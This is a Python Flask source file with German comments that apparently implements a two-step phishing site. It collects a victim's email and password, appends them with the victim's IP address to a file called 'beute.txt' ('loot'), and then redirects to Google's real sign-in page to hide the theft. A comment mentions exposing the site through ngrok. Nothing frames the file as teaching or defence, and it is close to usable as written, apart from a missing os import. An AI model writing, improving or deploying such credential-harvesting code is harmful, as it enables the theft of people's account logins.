from flask import Flask, render_template, request, redirect
import requests

app = Flask(__name__)

# Automatischer Pfad für die Datei (funktioniert überall)
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
BEUTE_PFAD = os.path.join(BASE_DIR, "beute.txt")

@app.route('/')
def home():
    # Schritt 1: E-Mail-Eingabe
    return render_template('login.html')

@app.route('/login', methods=['POST'])
def login():
    # E-Mail zwischenspeichern und weiter zum Passwort
    user_email = request.form.get('user')
    return redirect(f'/password?email={user_email}')

@app.route('/password')
def password():
    # Schritt 2: Passwort-Seite anzeigen
    user_email = request.args.get('email')
    return render_template('password.html', user_email=user_email)

@app.route('/submit', methods=['POST'])
def submit():
    # Schritt 3: Daten abgreifen und SPEICHERN
    user_email = request.form.get('user_email')
    pw = request.form.get('pw')
    user_ip = request.remote_addr

    # Speichern in beute.txt
    if user_email and pw:
        with open(BEUTE_PFAD, "a", encoding="utf-8") as f:
            f.write(f"EMAIL: {user_email} | PW: {pw} | IP: {user_ip}\n")
        
        print(f"\n[!] DATENSATZ GESPEICHERT: {user_email}")
    
    # Sofortige Umleitung zu Google (kein 2FA-Template nötig!)
    return redirect("https://accounts.google.com/signin")

if __name__ == '__main__':
    # Wir nutzen 127.0.0.1 statt 0.0.0.0 für maximale Kompatibilität mit ngrok
    app.run(debug=True, host='127.0.0.1', port=5001)
